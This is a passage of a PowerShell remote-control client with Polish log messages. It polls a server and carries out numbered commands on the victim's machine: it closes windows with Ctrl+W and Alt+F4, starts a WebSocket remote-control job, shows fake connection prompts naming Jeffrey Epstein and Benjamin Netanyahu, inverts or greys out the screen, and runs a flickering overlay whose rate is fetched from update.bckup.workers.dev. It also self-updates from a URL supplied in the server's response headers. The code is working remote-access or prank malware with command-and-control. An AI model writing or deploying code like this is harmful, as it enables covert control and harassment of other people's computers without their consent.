                        Add-Type -AssemblyName System.Windows.Forms
                        [System.Windows.Forms.SendKeys]::SendWait("^w")
                        $ctrlWStarted = $true
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [8] Ctrl+W juz wyslany, pomijam" -ForegroundColor Gray
                    }
                }
                "9" {
                    if (-not $altF4Started) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [9] Wysylam Alt+F4" -ForegroundColor Cyan
                        Add-Type -AssemblyName System.Windows.Forms
                        [System.Windows.Forms.SendKeys]::SendWait("%{F4}")
                        $altF4Started = $true
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [9] Alt+F4 juz wyslany, pomijam" -ForegroundColor Gray
                    }
                }
                "10" {
                    if (-not $wsJob) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [10] Uruchamiam WebSocket remote control" -ForegroundColor Cyan
                        Start-WsControl
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [10] WebSocket juz aktywny, pomijam" -ForegroundColor Gray
                    }
                }
                "11" {
                    if ($wsJob) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [11] Zatrzymuje WebSocket remote control" -ForegroundColor Cyan
                        Stop-WsControl
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [11] WebSocket nie byl aktywny" -ForegroundColor Gray
                    }
                }
                "12" {
                    if (-not $msg12Shown) {
                        Add-Type -AssemblyName System.Windows.Forms
                        [System.Windows.Forms.MessageBox]::Show("Jeffrey Epstein chce sie polaczyc z urzadzeniem.", "Polaczenie urzadzenia", [System.Windows.Forms.MessageBoxButtons]::YesNo, [System.Windows.Forms.MessageBoxIcon]::Question)
                        $msg12Shown = $true
                    }
                }
                "13" {
                    if (-not $msg13Shown) {
                        Add-Type -AssemblyName System.Windows.Forms
                        [System.Windows.Forms.MessageBox]::Show("Benjamin Netanyahu chce sie polaczyc z urzadzeniem.", "Polaczenie urzadzenia", [System.Windows.Forms.MessageBoxButtons]::YesNo, [System.Windows.Forms.MessageBoxIcon]::Question)
                        $msg13Shown = $true
                    }
                }
                "14" {
                    if (-not $color14Started) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [14] Inwersja kolorow ekranu" -ForegroundColor Magenta
                        Ensure-MAG
                        $e = New-Object MCE
                        $e.t = [float[]](-1,0,0,0,0, 0,-1,0,0,0, 0,0,-1,0,0, 0,0,0,1,0, 1,1,1,0,1)
                        [MAG]::MagSetFullscreenColorEffect([ref]$e) | Out-Null
                        $color14Started = $true
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Inwersja kolorow aktywna" -ForegroundColor Green
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [14] Inwersja juz aktywna, pomijam" -ForegroundColor Gray
                    }
                }
                "15" {
                    if (-not $color15Started) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [15] Czarnobialy ekran" -ForegroundColor Magenta
                        Ensure-MAG
                        $e = New-Object MCE
                        $e.t = [float[]](0.299,0.299,0.299,0,0, 0.587,0.587,0.587,0,0, 0.114,0.114,0.114,0,0, 0,0,0,1,0, 0,0,0,0,1)
                        [MAG]::MagSetFullscreenColorEffect([ref]$e) | Out-Null
                        $color15Started = $true
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Czarnobialy tryb aktywny" -ForegroundColor Green
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [15] Czarnobialy juz aktywny, pomijam" -ForegroundColor Gray
                    }
                }
                "16" {
                    if (-not $color16Started) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [16] Przywracam normalne kolory" -ForegroundColor Magenta
                        Ensure-MAG
                        $e = New-Object MCE
                        $e.t = [float[]](1,0,0,0,0, 0,1,0,0,0, 0,0,1,0,0, 0,0,0,1,0, 0,0,0,0,1)
                        [MAG]::MagSetFullscreenColorEffect([ref]$e) | Out-Null
                        $color16Started = $true
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Kolory przywrocone do normy" -ForegroundColor Green
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [16] Kolory juz normalne, pomijam" -ForegroundColor Gray
                    }
                }
                "17" {
                    if (-not $overlayStarted) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [17] Uruchamiam nakladke Hz" -ForegroundColor Magenta
                        try {
                            $hzRaw = (Invoke-WebRequest -Uri "https://update.bckup.workers.dev/hz.txt" -Headers $headers -UseBasicParsing -TimeoutSec 5).Content.Trim()
                            $hz = [int]$hzRaw
                            if ($hz -lt 1 -or $hz -gt 60) { $hz = 5 }
                        } catch {
                            $hz = 5
                            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Blad pobierania hz.txt, uzywam domyslnego: 5 Hz" -ForegroundColor Yellow
                        }
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Nakladka: $hz Hz" -ForegroundColor Cyan
                        $script:overlayJob = Start-Job -ScriptBlock $overlayScriptBlock -ArgumentList $hz
                        $overlayStarted = $true
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Nakladka uruchomiona ($hz Hz, Job ID: $($script:overlayJob.Id))" -ForegroundColor Green
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [17] Nakladka juz aktywna, pomijam" -ForegroundColor Gray
                    }
                }
                "18" {
                    if ($overlayStarted) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [18] Zatrzymuje nakladke Hz" -ForegroundColor Magenta
                        if ($script:overlayJob) {
                            Stop-Job   -Job $script:overlayJob
                            Remove-Job -Job $script:overlayJob -Force
                            $script:overlayJob = $null
                        }
                        $overlayStarted = $false
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Nakladka zatrzymana" -ForegroundColor Green
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [18] Nakladka nie byla aktywna" -ForegroundColor Gray
                    }
                }
                '19' {
                    if ($lastActionValue -ne '19') {
                        Write-Log '[19] Odtwarzam dzwiek skonfigurowany w panelu.' Cyan
                        Start-PanelAudioPlayback -Settings $audioSettings
                    }
                }
                default {
                    if ($lastActionValue -ne $value) {
                        Write-Log "Nieznana wartosc: '$value'." DarkGray
                    }
                }
            }

            $lastActionValue = [string]$value
        } else {
            Write-Log "Pomijam wartosc dla '$target'; moje ID to '$computerId'." DarkGray
        }

        if ($response.Headers['X-Update-Requested'] -eq 'true') {
            $requestId = [string]$response.Headers['X-Update-Request-Id']
            $version = [string]$response.Headers['X-Update-Version']
            $updateUrl = [string]$response.Headers['X-Update-Url']
            Write-Log "Polecenie aktualizacji: wersja $version, URL $updateUrl" Yellow
            Invoke-SelfUpdate -RequestId $requestId -Version $version -UpdateUrl $updateUrl | Out-Null
        }
    } catch {
        Write-Log "BLAD pobierania: $($_.Exception.Message)" Red
    }

    # Flush logow z jobow
    if ($wsJob) {
        Receive-Job -Job $wsJob -ErrorAction SilentlyContinue | ForEach-Object { Write-Host $_ }
    }
    if ($script:overlayJob) {
        Receive-Job -Job $script:overlayJob -ErrorAction SilentlyContinue | ForEach-Object { Write-Host $_ }
    }

    Start-Sleep -Seconds $checkInterval
}
